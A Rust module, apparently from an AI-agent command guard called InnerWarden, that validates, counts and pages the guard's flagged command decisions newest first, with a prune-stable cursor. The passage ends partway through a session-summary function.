//! One decision at a time, for a reader who asks "what did my agent try, and
//! what should I do about it".
//!
//! [`Graph::cases_page`] answers by SESSION: one accordion per session, its
//! commands inside, capped at 500. On a real machine that was one session
//! holding 15,390 decisions, ten sessions holding none, and a flagged command
//! somewhere on page 31 of an accordion. This module answers by DECISION: a
//! flat, newest-first page of the decisions the guard flagged, with the facts
//! a person needs beside each one (which channel screened it, which agent
//! asked when the caller was told, the folder it ran in, and the rule behind
//! the flag), counts that add up, and a cursor that survives a prune.
//!
//! Pure and I/O free like the rest of this crate: the CLI turns these records
//! into sentences, this module only counts and pages.

use crate::{command_session, Graph, Node};
use serde::Serialize;
use std::collections::{BTreeMap, HashMap};

/// The channel that screened a decision.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum DecisionChannel {
    /// An agent's shell hook (`innerwarden hook`).
    Hook,
    /// An MCP connection through the proxy (`innerwarden proxy`).
    Mcp,
    /// A person running `innerwarden check` by hand.
    Check,
}

impl DecisionChannel {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Hook => "hook",
            Self::Mcp => "mcp",
            Self::Check => "check",
        }
    }

    fn parse(value: &str) -> Option<Self> {
        match value {
            "hook" => Some(Self::Hook),
            "mcp" => Some(Self::Mcp),
            "check" => Some(Self::Check),
            _ => None,
        }
    }
}

/// Where a screened command came from, as the recording path knows it.
///
/// Every field is optional. `agent` in particular is written only when the
/// caller was TOLD which agent it serves (a `--agent` flag the connect step
/// wrote); it is never inferred from the shape of a payload, because other
/// agents copy the shapes of the ones this product knows.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct DecisionOrigin {
    pub channel: Option<DecisionChannel>,
    /// A lowercase agent id (`claude-code`, `cursor`).
    pub agent: Option<String>,
    /// The folder the command ran in, as a BASENAME. A path is refused.
    pub project: Option<String>,
    /// The ids of the rules behind the verdict, primary first.
    pub rules: Vec<String>,
    /// The instance id a launcher gave the jail this command ran in. A LABEL:
    /// it says which launch the hook believes it belongs to, and proves
    /// nothing by itself.
    pub instance_id: Option<String>,
    /// The session id the agent put in its own payload. Untrusted: the agent
    /// chooses it.
    pub session_id: Option<String>,
    /// How the hook came to know the instance: `declared`, `observed` or
    /// `confined`. Only a known word is kept.
    pub trust: Option<String>,
    /// Why the hook gave that level (a short snake_case word).
    pub trust_reason: Option<String>,
    /// The rule layer that made the decision (`hard`, `general`,
    /// `agent_type`, `instance`). Written only where per-agent profiles are
    /// in force; only a known word is kept.
    pub deciding_layer: Option<String>,
    /// The profile in force for the caller's agent type when the decision
    /// was made, by name. Written only beside a deciding layer.
    pub profile: Option<String>,
    /// The profile or the instance's exception would have allowed this, the
    /// instance did not run confined, and the general rules decided. Written
    /// only beside a deciding layer, and only when true.
    pub relaxation_withheld: bool,
    /// Who was asked about the rules for this decision: `host` when the hook
    /// asked the Active Defence agent on its host and got the contract's
    /// answer (`jail` is the hook's own reading). A LABEL the hook wrote.
    /// Written only beside a known trust; only a known word is kept.
    pub trust_source: Option<String>,
    /// The host's id for its decision (32 lowercase hex characters), from
    /// its answer. Written only beside a known trust.
    pub host_decision: Option<String>,
    /// The host's word for not relaxing, as it came (1 to 48 of `[a-z_]`),
    /// or `host_answer_invalid` when its answer was not the contract's.
    /// Written only beside a known trust.
    pub host_withheld: Option<String>,
    /// A call `innerwarden demo` sent, as the hook read it: recorded like
    /// any other, with this label beside it. Written only when true.
    pub demo: bool,
    /// Who handed the decision to the process that wrote it: `jail` when
    /// an AI Jail's launcher wrote what came through its record socket
    /// (the hook's decisions and any a program in the jail sent alike).
    /// None for a decision written by the process that made it. Only a
    /// known word is kept.
    pub reported_by: Option<String>,
}

const MAX_AGENT_CHARS: usize = 64;
const MAX_PROJECT_CHARS: usize = 120;
const MAX_RULES: usize = 16;
const MAX_RULE_CHARS: usize = 64;
const INSTANCE_ID_CHARS: usize = 32;
const MAX_SESSION_CHARS: usize = 120;
const MAX_REASON_CHARS: usize = 64;

/// The words a trust label may hold.
const TRUST_WORDS: [&str; 3] = ["declared", "observed", "confined"];

/// The words a deciding layer may hold.
const LAYER_WORDS: [&str; 4] = ["hard", "general", "agent_type", "instance"];

/// The words a trust source may hold.
const TRUST_SOURCE_WORDS: [&str; 2] = ["jail", "host"];
const REPORTED_BY_WORDS: [&str; 1] = ["jail"];

/// A host decision id: 32 lowercase hex characters.
fn valid_host_decision(id: &str) -> bool {
    valid_instance(id)
}

/// A host's word for not relaxing, kept without being read: 1 to 48 of
/// `[a-z_]`.
fn valid_host_withheld(word: &str) -> bool {
    !word.is_empty()
        && word.len() <= 48
        && word.bytes().all(|b| b.is_ascii_lowercase() || b == b'_')
}

/// An instance id is 32 lowercase hex characters (the launcher's 16 random
/// bytes), the same shape `agent_guard::identity::is_instance_id` accepts.
fn valid_instance(id: &str) -> bool {
    id.len() == INSTANCE_ID_CHARS
        && id
            .bytes()
            .all(|b| b.is_ascii_digit() || (b'a'..=b'f').contains(&b))
}

fn valid_session(session: &str) -> bool {
    let count = session.chars().count();
    count > 0 && count <= MAX_SESSION_CHARS && !session.chars().any(char::is_control)
}

fn valid_reason(reason: &str) -> bool {
    !reason.is_empty()
        && reason.len() <= MAX_REASON_CHARS
        && reason
            .bytes()
            .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'_')
}

fn valid_agent(agent: &str) -> bool {
    !agent.is_empty()
        && agent.len() <= MAX_AGENT_CHARS
        && agent
            .bytes()
            .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'-' || b == b'_')
}

fn valid_project(project: &str) -> bool {
    let count = project.chars().count();
    count > 0
        && count <= MAX_PROJECT_CHARS
        && !project.contains(['/', '\\'])
        && project != "."
        && project != ".."
        && !project.chars().any(char::is_control)
}

fn valid_rule(rule: &str) -> bool {
    !rule.is_empty()
        && rule.len() <= MAX_RULE_CHARS
        && rule
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-' | b'.' | b':'))
}

impl DecisionOrigin {
    /// The instance id, if it has the shape of one.
    pub fn instance_label(&self) -> Option<&str> {
        self.instance_id.as_deref().filter(|id| valid_instance(id))
    }

    /// The trust word, if it is one of the known three.
    pub fn trust_label(&self) -> Option<&str> {
        self.trust
            .as_deref()
            .filter(|word| TRUST_WORDS.contains(word))
    }

    /// The deciding layer, if it is one of the known four.
    pub fn layer_label(&self) -> Option<&str> {
        self.deciding_layer
            .as_deref()
            .filter(|word| LAYER_WORDS.contains(word))
    }

    /// Write the fields this origin carries onto a command node's attributes.
    /// A field that fails its shape check is dropped, never repaired: a record
    /// with no agent is honest, one with a guessed agent is not.
    pub(crate) fn write_attrs(&self, attrs: &mut BTreeMap<String, String>) {
        if let Some(channel) = self.channel {
            attrs.insert("channel".into(), channel.as_str().into());
        }
        if let Some(agent) = self.agent.as_deref().filter(|agent| valid_agent(agent)) {
            attrs.insert("agent".into(), agent.into());
        }
        if let Some(project) = self
            .project
            .as_deref()
            .map(str::trim)
            .filter(|project| valid_project(project))
        {
            attrs.insert("project".into(), project.into());
        }
        let mut rules: Vec<&str> = Vec::new();
        for rule in &self.rules {
            let rule = rule.trim();
            if valid_rule(rule) && !rules.contains(&rule) {
                rules.push(rule);
            }
            if rules.len() == MAX_RULES {
                break;
            }
        }
        if !rules.is_empty() {
            attrs.insert("rules".into(), rules.join(","));
        }
        if let Some(instance) = self.instance_label() {
            attrs.insert("instance_id".into(), instance.into());
        }
        if let Some(session) = self
            .session_id
            .as_deref()
            .map(str::trim)
            .filter(|session| valid_session(session))
        {
            attrs.insert("session_id".into(), session.into());
        }
        if let Some(trust) = self.trust_label() {
            attrs.insert("trust".into(), trust.into());
            if let Some(reason) = self.trust_reason.as_deref().filter(|r| valid_reason(r)) {
                attrs.insert("trust_reason".into(), reason.into());
            }
            if let Some(source) = self
                .trust_source
                .as_deref()
                .filter(|word| TRUST_SOURCE_WORDS.contains(word))
            {
                attrs.insert("trust_source".into(), source.into());
            }
            if let Some(id) = self
                .host_decision
                .as_deref()
                .filter(|id| valid_host_decision(id))
            {
                attrs.insert("host_decision".into(), id.into());
            }
            if let Some(word) = self
                .host_withheld
                .as_deref()
                .filter(|word| valid_host_withheld(word))
            {
                attrs.insert("host_withheld".into(), word.into());
            }
        }
        if let Some(layer) = self.layer_label() {
            attrs.insert("deciding_layer".into(), layer.into());
            if let Some(profile) = self.profile.as_deref().filter(|p| valid_agent(p)) {
                attrs.insert("profile".into(), profile.into());
            }
            if self.relaxation_withheld {
                attrs.insert("relaxation_withheld".into(), "true".into());
            }
        }
        if self.demo {
            attrs.insert("demo".into(), "true".into());
        }
        if let Some(word) = self
            .reported_by
            .as_deref()
            .filter(|word| REPORTED_BY_WORDS.contains(word))
        {
            attrs.insert("reported_by".into(), word.into());
        }
    }
}

/// Which instance asked and which layer decided, as a command node recorded
/// it: every field re-checked on the way out, the way it was on the way in.
/// The instance, session and trust are LABELS the hook wrote; they prove
/// nothing by themselves.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize)]
pub struct DecisionIdentity {
    pub instance_id: Option<String>,
    pub session_id: Option<String>,
    /// `declared`, `observed` or `confined`.
    pub trust: Option<String>,
    pub trust_reason: Option<String>,
    pub deciding_layer: Option<String>,
    pub profile: Option<String>,
    pub relaxation_withheld: bool,
    /// `jail` or `host`, beside a trust.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub trust_source: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub host_decision: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub host_withheld: Option<String>,
}

/// The identity labels of one command node, or `None` when it holds none
/// (every node written without a jail and without profiles).
fn identity_of(node: &Node) -> Option<DecisionIdentity> {
    let trust = attr(node, "trust").filter(|word| TRUST_WORDS.contains(word));
    let layer = attr(node, "deciding_layer").filter(|word| LAYER_WORDS.contains(word));
    let beside_trust = |key: &str, valid: fn(&str) -> bool| {
        trust
            .and(attr(node, key))
            .filter(|value| valid(value))
            .map(str::to_string)
    };
    let identity = DecisionIdentity {
        instance_id: attr(node, "instance_id")
            .filter(|id| valid_instance(id))
            .map(str::to_string),
        session_id: attr(node, "session_id")
            .filter(|session| valid_session(session))
            .map(str::to_string),
        trust: trust.map(str::to_string),
        trust_reason: trust
            .and(attr(node, "trust_reason"))
            .filter(|reason| valid_reason(reason))
            .map(str::to_string),
        deciding_layer: layer.map(str::to_string),
        profile: layer
            .and(attr(node, "profile"))
            .filter(|profile| valid_agent(profile))
            .map(str::to_string),
        relaxation_withheld: layer.is_some() && attr(node, "relaxation_withheld") == Some("true"),
        trust_source: beside_trust("trust_source", |word| TRUST_SOURCE_WORDS.contains(&word)),
        host_decision: beside_trust("host_decision", valid_host_decision),
        host_withheld: beside_trust("host_withheld", valid_host_withheld),
    };
    (identity.instance_id.is_some()
        || identity.session_id.is_some()
        || identity.trust.is_some()
        || identity.deciding_layer.is_some())
    .then_some(identity)
}

/// One session an instance's hook named, as its commands recorded it.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize)]
pub struct InstanceSession {
    /// The session id the agent put in its own payload. A label.
    pub session_id: String,
    pub first_at_ms: Option<u64>,
    pub last_at_ms: Option<u64>,
    /// The newest decision of this session the guard flagged, by id.
    pub case_id: Option<String>,
}

/// What the record holds about one instance id: the hook's newest label
/// and the sessions it named. Every value is a label the hook wrote.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct InstanceActivity {
    /// The trust word of the newest command that carried one.
    pub trust: Option<String>,
    pub trust_reason: Option<String>,
    /// The newest command recorded for the instance.
    pub last_at_ms: Option<u64>,
    /// How many of its calls were refused before they ran.
    pub refused: u64,
    /// Newest first.
    pub sessions: Vec<InstanceSession>,
}

/// What finally happened to a decision, as one key. The same keys the lane
/// cards split a count by, so a row and the bar above it can never disagree.
pub const OUTCOME_KEYS: [&str; 7] = [
    "refused_before_run",
    "unsafe_may_have_run",
    "would_have_refused",
    "flagged_ran",
    "allowed",
    "checked_only",
    "unplaced",
];

fn attr<'a>(node: &'a Node, key: &str) -> Option<&'a str> {
    node.attrs.get(key).map(String::as_str)
}

/// The outcome key of one command node.
///
/// Outcome first, then verdict: a refusal is a refusal whatever the verdict
/// said, and "it ran" is split by what the rules thought of it. A check by
/// hand ran nothing. A node that never recorded an outcome (every record older
/// than the field) is `unplaced`, never `allowed`: absence is not an allow.
pub fn outcome_key(node: &Node) -> &'static str {
    if attr(node, "mode_at_decision") == Some("check") {
        return "checked_only";
    }
    match attr(node, "outcome") {
        Some("blocked") => "refused_before_run",
        Some("would_block") => "would_have_refused",
        Some("screened") => "checked_only",
        Some("allowed") => match attr(node, "recommendation") {
            Some("deny") => "unsafe_may_have_run",
            Some("review") => "flagged_ran",
            Some("allow") => "allowed",
            _ => "unplaced",
        },
        _ => "unplaced",
    }
}

/// A decision the guard flagged: the rules said deny or review, or the guard
/// refused it (or would have).
pub fn is_flagged(node: &Node) -> bool {
    matches!(attr(node, "recommendation"), Some("deny" | "review"))
        || matches!(attr(node, "outcome"), Some("blocked" | "would_block"))
}

/// A flagged decision an AGENT made. A command a person checked by hand with
/// `innerwarden check` is not something the agent did, so it is left out of
/// every "flagged" count and list unless the reader asks for checks.
pub fn is_flagged_agent_action(node: &Node) -> bool {
    is_flagged(node) && outcome_key(node) != "checked_only"
}

/// The prefix this CLI writes before an MCP tool call's summary.
const MCP_LABEL_PREFIX: &str = "MCP · ";

/// See [`Graph::screening_evidence`].
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub struct ScreeningEvidence {
    /// Decisions an agent's hook or the MCP proxy recorded.
    pub through_agents: u64,
    /// When the newest of those was recorded, if any says.
    pub newest_through_agents_ms: Option<u64>,
    /// Checks run by hand, drills and verify runs included.
    pub by_hand: u64,
    /// Calls `innerwarden demo` sent through an agent's hook. They prove the
    /// hook answers, not that the agent's own commands reach it, so they are
    /// counted apart and never move `newest_through_agents_ms`.
    pub from_demo: u64,
}

/// Whether a decision is one `innerwarden demo` sent: the hook records it
/// like an agent's, with `demo: true` beside it.
pub fn is_demo(node: &Node) -> bool {
    attr(node, "demo") == Some("true")
}

/// The channel of a node: the one it recorded, or, for a node written before
/// the field existed, the one this producer's own formats name. A check by
/// hand records its mode; an MCP call records the proxy's session prefix and
/// label prefix; anything else the guardrail recorded came through a hook.
pub fn channel_of(node: &Node) -> &'static str {
    if let Some(channel) = attr(node, "channel").and_then(DecisionChannel::parse) {
        return channel.as_str();
    }
    if attr(node, "mode_at_decision") == Some("check") {
        return "check";
    }
    let session = command_session(&node.id).unwrap_or_default();
    if node.label.starts_with(MCP_LABEL_PREFIX) || session.starts_with("mcp:") {
        return "mcp";
    }
    match attr(node, "source") {
        None | Some("guardrail") => "hook",
        Some(_) => "unknown",
    }
}

fn rules_of(node: &Node) -> Vec<String> {
    attr(node, "rules")
        .map(|rules| {
            rules
                .split(',')
                .filter(|rule| valid_rule(rule))
                .map(str::to_string)
                .collect()
        })
        .unwrap_or_default()
}

/// The separator this CLI joins a verdict's reasons with (see the agent
/// guard's `analyze_command`).
const REASON_SEPARATOR: &str = "; ";

fn explanation_of(node: &Node) -> &str {
    attr(node, "explanation").unwrap_or("").trim()
}

/// FNV-1a, 64 bit: a stable, dependency-free digest for grouping equal text.
/// Equality grouping only; nothing here is a security boundary.
fn fnv64(text: &str) -> u64 {
    let mut hash: u64 = 0xcbf2_9ce4_8422_2325;
    for byte in text.as_bytes() {
        hash ^= u64::from(*byte);
        hash = hash.wrapping_mul(0x0100_0000_01b3);
    }
    hash
}

/// The key a decision's reason is grouped under: its primary rule id when the
/// node recorded one, and otherwise the whole explanation, compared for
/// equality. Nothing is parsed out of the prose: two records with the same
/// reasons in a different order are two groups, which is the honest cost of a
/// record older than the rule ids.
pub fn reason_key(node: &Node) -> String {
    if let Some(primary) = rules_of(node).into_iter().next() {
        return format!("rule:{primary}");
    }
    let explanation = explanation_of(node);
    if explanation.is_empty() {
        return "none".into();
    }
    format!("text:{:016x}", fnv64(explanation))
}

/// The words of a decision's first reason: the first clause of the
/// explanation, in the join format this CLI writes.
pub fn reason_words(node: &Node) -> String {
    explanation_of(node)
        .split(REASON_SEPARATOR)
        .next()
        .unwrap_or("")
        .trim()
        .to_string()
}

/// How many reasons the decision carried beyond its first.
pub fn reasons_more(node: &Node) -> usize {
    let rules = rules_of(node);
    if !rules.is_empty() {
        return rules.len() - 1;
    }
    let explanation = explanation_of(node);
    if explanation.is_empty() {
        return 0;
    }
    explanation
        .split(REASON_SEPARATOR)
        .count()
        .saturating_sub(1)
}

fn recorded_at_ms(node: &Node) -> Option<u64> {
    attr(node, "recorded_at_ms").and_then(|ms| ms.parse().ok())
}

fn seq_of(node: &Node) -> usize {
    attr(node, "seq")
        .and_then(|seq| seq.parse().ok())
        .or_else(|| {
            node.id
                .rsplit_once(':')
                .and_then(|(_, seq)| seq.parse().ok())
        })
        .unwrap_or(0)
}

/// The order of the list: newest recorded first, then by session and step,
/// newest step first. A node with no recorded time (older than the field)
/// sorts after every timed one. Built only from values a prune cannot change,
/// so a cursor taken before a prune still points at the same place after it.
#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord)]
struct OrderKey {
    ms: u64,
    session: String,
    seq: usize,
    id: String,
}

fn order_key(node: &Node) -> OrderKey {
    OrderKey {
        ms: recorded_at_ms(node).unwrap_or(0),
        session: command_session(&node.id).unwrap_or_default().to_string(),
        seq: seq_of(node),
        id: node.id.clone(),
    }
}

/// Where the next page starts: the last item of the previous one. Opaque to
/// the reader; it names a place in the order, never a position, so a prune
/// that drops the oldest material between two reads shifts nothing.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct DecisionCursor {
    ms: u64,
    id: String,
}

impl DecisionCursor {
    pub fn encode(&self) -> String {
        let hex: String = self.id.bytes().map(|b| format!("{b:02x}")).collect();
        format!("{}-{hex}", self.ms)
    }

    /// `None` for anything this module did not write.
    pub fn parse(value: &str) -> Option<Self> {
        let (ms, hex) = value.split_once('-')?;
        let ms: u64 = ms.parse().ok()?;
        if hex.is_empty() || hex.len() % 2 != 0 || hex.len() > 1_024 {
            return None;
        }
        let bytes: Option<Vec<u8>> = (0..hex.len())
            .step_by(2)
            .map(|at| u8::from_str_radix(hex.get(at..at + 2)?, 16).ok())
            .collect();
        let id = String::from_utf8(bytes?).ok()?;
        if !id.starts_with("cmd:") {
            return None;
        }
        Some(Self { ms, id })
    }

    fn key(&self) -> OrderKey {
        let session = command_session(&self.id).unwrap_or_default().to_string();
        let seq = self
            .id
            .rsplit_once(':')
            .and_then(|(_, seq)| seq.parse().ok())
            .unwrap_or(0);
        OrderKey {
            ms: self.ms,
            session,
            seq,
            id: self.id.clone(),
        }
    }
}

/// One decision, with everything a case needs and nothing it has to parse.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct DecisionRecord {
    pub id: String,
    pub session: String,
    pub seq: usize,
    pub command: String,
    /// True when the stored label was cut to fit the record.
    pub command_shortened: bool,
    pub channel: &'static str,
    pub agent: Option<String>,
    pub project: Option<String>,
    pub recommendation: String,
    pub outcome: String,
    pub mode_at_decision: String,
    pub outcome_key: &'static str,
    pub recorded_at_ms: Option<u64>,
    pub decided_by: String,
    pub risk: Option<i64>,
    pub reason_key: String,
    pub reason_words: String,
    pub reasons_more: usize,
    pub rules: Vec<String>,
    pub categories: Vec<String>,
    pub asi: Vec<String>,
    pub explanation: String,
    pub flagged: bool,
    /// Which instance asked and which layer decided, where the node holds
    /// it. Absent on every record written without a jail or profiles.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub identity: Option<DecisionIdentity>,
}

/// A neighbour of a case in its session, for "Around it".
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct DecisionBrief {
    pub id: String,
    pub command: String,
    pub outcome_key: &'static str,
    pub recorded_at_ms: Option<u64>,
    pub flagged: bool,
}

/// What a session holds, counted over the whole record.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize)]
pub struct SessionFacts {
    /// The agent the newest decision in the session named, when any did.
    pub agent: Option<String>,
    /// The channel of the newest decision in the session.
    pub channel: &'static str,
    pub project: Option<String>,
    pub decisions: usize,
    pub flagged: usize,
    pub first_at_ms: Option<u64>,
    pub last_at_ms: Option<u64>,
}

/// How far back the record goes, and how much it holds.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize)]
pub struct RecordSpan {
    pub decisions: usize,
    /// Flagged decisions an agent made: checks by hand are not in here.
    pub flagged: usize,
    /// Decisions that were a check by hand (`innerwarden check`).
    pub checked: usize,
    pub oldest_at_ms: Option<u64>,
    pub newest_at_ms: Option<u64>,
    /// The record holds as many nodes as it keeps ([`Graph::MAX_NODES`]), so
    /// the oldest are dropped as new ones arrive: the span is the newest part
    /// of what was screened, not all of it.
    pub capped: bool,
}

/// One reason, counted per DECISION: a decision counts once, under its
/// primary reason, however many categories it also triggered.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct ReasonCount {
    pub key: String,
    pub words: String,
    /// The rule ids of the newest decision under this key.
    pub rules: Vec<String>,
    pub count: usize,
    /// The decisions under this key by outcome key, non-zero keys only. Adds
    /// up to `count`.
    pub by_outcome: BTreeMap<&'static str, usize>,
    /// The newest decision's whole explanation, as stored, at most
    /// [`MAX_REASON_EXPLANATION_CHARS`] characters: `words` is only its first
    /// clause, and a reader may need a later one to say what it was.
    pub explanation: String,
}

/// The most characters of an explanation a reason carries. The record keeps
/// no more than this per decision.
pub const MAX_REASON_EXPLANATION_CHARS: usize = 300;

/// One session that has decisions in the record: what [`SessionFacts`] says
/// about it, and its decisions by outcome key (non-zero keys only).
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct SessionSummary {
    /// The session, as a decision's `session` names it.
    pub id: String,
    pub facts: SessionFacts,
    pub by_outcome: BTreeMap<&'static str, usize>,
}

/// What a page asks for. Every filter narrows; none widens.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct DecisionQuery {
    /// Only decisions the guard flagged (the default for a case list).
    pub flagged_only: bool,
    pub outcome: Option<String>,
    pub verdict: Option<String>,
    pub reason: Option<String>,
    /// Leave one reason out: the reader hid it from the list. A view only;
    /// the guard keeps flagging it.
    pub reason_not: Option<String>,
    pub session: Option<String>,
    /// A case-insensitive substring of the command.
    pub text: Option<String>,
    pub cursor: Option<DecisionCursor>,
    pub limit: usize,
}

impl Default for DecisionQuery {
    fn default() -> Self {
        Self {
            flagged_only: true,
            outcome: None,
            verdict: None,
            reason: None,
            reason_not: None,
            session: None,
            text: None,
            cursor: None,
            limit: 25,
        }
    }
}

/// Upper bound on one page, so a request can never ask for the whole record.
pub const MAX_DECISIONS_PAGE: usize = 50;

/// How many reasons a page names; the rest are counted in `reasons_distinct`.
pub const REASONS_SHOWN: usize = 8;

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct DecisionsPage {
    pub items: Vec<DecisionRecord>,
    pub next_cursor: Option<String>,
    /// Decisions matching every filter.
    pub total: usize,
    /// Flagged decisions an agent made in the whole record, whatever the
    /// filters. Checks by hand are not counted.
    pub flagged_total: usize,
    /// The matching decisions by outcome, with the outcome filter set aside, so
    /// the bar beside a filtered list still shows every outcome. Adds up to
    /// `total` when no outcome filter is set.
    pub by_outcome: BTreeMap<&'static str, usize>,
    /// The most frequent reasons among the flagged decisions, with every filter
    /// but the reason applied.
    pub reasons: Vec<ReasonCount>,
    pub reasons_distinct: usize,
    pub record: RecordSpan,
    /// The sessions of the items on this page, counted over the whole record.
    pub sessions: BTreeMap<String, SessionFacts>,
}

/// One flagged decision, reduced to what a count by concern needs.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct FlaggedSummary {
    pub outcome_key: &'static str,
    pub rules: Vec<String>,
    /// The words of its first reason, for a record older than rule ids.
    pub reason_words: String,
}

/// A decision and the commands just before and after it in its session.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct DecisionDetail {
    pub item: DecisionRecord,
    pub before: Vec<DecisionBrief>,
    pub after: Vec<DecisionBrief>,
    pub session: SessionFacts,
}

/// The agent's commands over a window, split by outcome: the one tally the
/// Overview's agent card counts.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize)]
pub struct Tally {
    pub count: usize,
    pub parts: BTreeMap<&'static str, usize>,
    pub flagged: usize,
    /// The newest flagged decision in the window.
    pub latest_flagged: Option<DecisionRecord>,
    /// Every command counted ran in monitor mode.
    pub all_monitor: bool,
}

/// The keys the agent's tally splits by, in reading order: what InnerWarden
/// refused, what ran while judged unsafe, what it would have refused, what
/// ran while flagged, what was allowed, and what the record cannot place.
pub const TALLY_KEYS: [&str; 6] = [
    "refused_before_run",
    "unsafe_may_have_run",
    "would_have_refused",
    "flagged_ran",
    "allowed",
    "unplaced",
];

struct Row<'a> {
    node: &'a Node,
    key: OrderKey,
    flagged: bool,
    outcome: &'static str,
    reason: String,
    session: &'a str,
}

fn session_matches(filter: &str, session: &str) -> bool {
    let filter = filter.strip_prefix("session:").unwrap_or(filter);
    filter == session
}

impl Graph {
    fn command_rows(&self) -> Vec<Row<'_>> {
        self.nodes
            .iter()
            .filter(|node| node.kind == "command")
            .map(|node| Row {
                node,
                key: order_key(node),
                flagged: is_flagged(node),
                outcome: outcome_key(node),
                reason: reason_key(node),
                session: command_session(&node.id).unwrap_or_default(),
            })
            .collect()
    }

    fn decision_record(&self, node: &Node, out: &HashMap<&str, Vec<&str>>) -> DecisionRecord {
        let linked = |kind: &str| -> Vec<String> {
            let mut labels: Vec<String> = out
                .get(node.id.as_str())
                .into_iter()
                .flatten()
                .filter_map(|to| self.nodes.iter().find(|n| n.id == *to))
                .filter(|n| n.kind == kind)
                .map(|n| n.label.clone())
                .collect();
            labels.dedup();
            labels
        };
        let text = |key: &str| attr(node, key).unwrap_or("unknown").to_string();
        DecisionRecord {
            id: node.id.clone(),
            session: command_session(&node.id).unwrap_or_default().to_string(),
            seq: seq_of(node),
            command: node.label.clone(),
            command_shortened: node.label.ends_with('…') && node.label.chars().count() >= 120,
            channel: channel_of(node),
            agent: attr(node, "agent")
                .filter(|agent| valid_agent(agent))
                .map(str::to_string),
            project: attr(node, "project")
                .filter(|project| valid_project(project))
                .map(str::to_string),
            recommendation: text("recommendation"),
            outcome: text("outcome"),
            mode_at_decision: text("mode_at_decision"),
            outcome_key: outcome_key(node),
            recorded_at_ms: recorded_at_ms(node),
            decided_by: text("decided_by"),
            risk: attr(node, "risk").and_then(|risk| risk.parse().ok()),
            reason_key: reason_key(node),
            reason_words: reason_words(node),
            reasons_more: reasons_more(node),
            rules: rules_of(node),
            categories: linked("category"),
            asi: linked("asi"),
            explanation: explanation_of(node).to_string(),
            flagged: is_flagged(node),
            identity: identity_of(node),
        }
    }

    /// What the record holds about each instance id its commands named: the
    /// hook's newest trust label, the newest command, and up to
    /// `max_sessions` sessions, newest first. Only an id of the right shape
    /// is a key; nothing here is proof of anything.
    pub fn instance_activity(&self, max_sessions: usize) -> BTreeMap<String, InstanceActivity> {
        struct Seen<'a> {
            activity: InstanceActivity,
            trust_key: Option<OrderKey>,
            sessions: BTreeMap<&'a str, (InstanceSession, Option<OrderKey>)>,
        }
        let mut seen: BTreeMap<String, Seen<'_>> = BTreeMap::new();
        for row in self.command_rows() {
            let Some(id) = attr(row.node, "instance_id").filter(|id| valid_instance(id)) else {
                continue;
            };
            let entry = seen.entry(id.to_string()).or_insert_with(|| Seen {
                activity: InstanceActivity::default(),
                trust_key: None,
                sessions: BTreeMap::new(),
            });
            if outcome_key(row.node) == "refused_before_run" {
                entry.activity.refused += 1;
            }
            let ms = recorded_at_ms(row.node);
            if let Some(ms) = ms {
                entry.activity.last_at_ms =
                    Some(entry.activity.last_at_ms.map_or(ms, |last| last.max(ms)));
            }
            if let Some(trust) = attr(row.node, "trust").filter(|word| TRUST_WORDS.contains(word)) {
                if entry.trust_key.as_ref().is_none_or(|key| row.key > *key) {
                    entry.trust_key = Some(row.key.clone());
                    entry.activity.trust = Some(trust.to_string());
                    entry.activity.trust_reason = attr(row.node, "trust_reason")
                        .filter(|reason| valid_reason(reason))
                        .map(str::to_string);
                }
            }
            let Some(session) = attr(row.node, "session_id").filter(|s| valid_session(s)) else {
                continue;
            };
            let (facts, case_key) = entry.sessions.entry(session).or_insert_with(|| {
                (
                    InstanceSession {
                        session_id: session.to_string(),
                        ..InstanceSession::default()
                    },
                    None,
                )
            });
            if let Some(ms) = ms {
                facts.first_at_ms = Some(facts.first_at_ms.map_or(ms, |first| first.min(ms)));
                facts.last_at_ms = Some(facts.last_at_ms.map_or(ms, |last| last.max(ms)));
            }
            if is_flagged_agent_action(row.node) && case_key.as_ref().is_none_or(|k| row.key > *k) {
                *case_key = Some(row.key.clone());
                facts.case_id = Some(row.node.id.clone());
            }
        }
        seen.into_iter()
            .map(|(id, seen)| {
                let mut activity = seen.activity;
                let mut sessions: Vec<InstanceSession> =
                    seen.sessions.into_values().map(|(s, _)| s).collect();
                sessions.sort_by(|a, b| {
                    b.last_at_ms
                        .cmp(&a.last_at_ms)
                        .then_with(|| a.session_id.cmp(&b.session_id))
                });
                sessions.truncate(max_sessions);
                activity.sessions = sessions;
                (id, activity)
            })
            .collect()
    }

    /// Out-edges to categories and OWASP ids, by command id. Built once per
    /// read, and only over the edges that can carry them.
    fn linked_edges(&self) -> HashMap<&str, Vec<&str>> {
        let mut out: HashMap<&str, Vec<&str>> = HashMap::new();
        for edge in &self.edges {
            if edge.kind == "triggered" || edge.kind == "flags" {
                out.entry(edge.from.as_str())
                    .or_default()
                    .push(edge.to.as_str());
            }
        }
        out
    }

    fn session_facts(&self, rows: &[Row<'_>]) -> HashMap<String, SessionFacts> {
        let mut facts: HashMap<String, (SessionFacts, OrderKey)> = HashMap::new();
